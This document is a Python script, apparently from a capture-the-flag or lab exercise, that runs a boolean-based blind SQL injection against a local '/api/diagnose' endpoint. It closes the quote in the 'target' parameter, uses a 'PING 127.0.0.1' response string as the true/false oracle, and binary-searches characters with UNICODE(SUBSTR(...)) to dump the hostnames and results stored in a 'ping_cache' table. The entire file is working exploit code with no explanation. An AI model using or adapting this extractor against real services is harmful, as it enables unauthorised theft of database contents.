import urllib.request
import urllib.parse
import sys

base_url = "http://127.0.0.1:26787/api/diagnose"

def query(payload):
    url = base_url + "?target=" + urllib.parse.quote("127.0.0.1' " + payload + "--")
    try:
        resp = urllib.request.urlopen(url, timeout=5)
        data = resp.read().decode()
        return "PING 127.0.0.1" in data
    except:
        return False

def check_length(payload_prefix):
    for l in range(1, 501):
        if query(f"AND LENGTH({payload_prefix})={l}"):
            return l
    return None

def extract_char(payload_prefix, pos):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if query(f"AND UNICODE(SUBSTR({payload_prefix},{pos},1))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

def extract_string(payload_prefix, max_len=500):
    length = check_length(payload_prefix)
    if length is None:
        return f"LEN_UNKNOWN"
    print(f"  Length: {length}")
    result = ""
    for pos in range(1, length + 1):
        c = extract_char(payload_prefix, pos)
        result += c
        sys.stdout.write(c)
        sys.stdout.flush()
    print()
    return result

print("=== Extracting ping_cache table ===")

# Count rows
for cnt in range(1, 20):
    if query(f"AND (SELECT COUNT(*) FROM ping_cache)={cnt}"):
        print(f"Rows in ping_cache: {cnt}")
        break

# Extract each row
for i in range(10):
    exists = query(f"AND (SELECT COUNT(*) FROM ping_cache WHERE rowid IN (SELECT rowid FROM ping_cache LIMIT 1 OFFSET {i}))>0")
    if not exists:
        print(f"No more rows at offset {i}")
        break
    
    print(f"\n--- Row {i} ---")
    print("Extracting hostname...")
    hostname = extract_string(f"(SELECT hostname FROM ping_cache LIMIT 1 OFFSET {i})")
    print(f"Hostname: {hostname}")
    
    print("Extracting result...")
    result = extract_string(f"(SELECT result FROM ping_cache LIMIT 1 OFFSET {i})")
    print(f"Result length: {len(result)}")
    print(f"Result (first 200 chars): {result[:200]}")

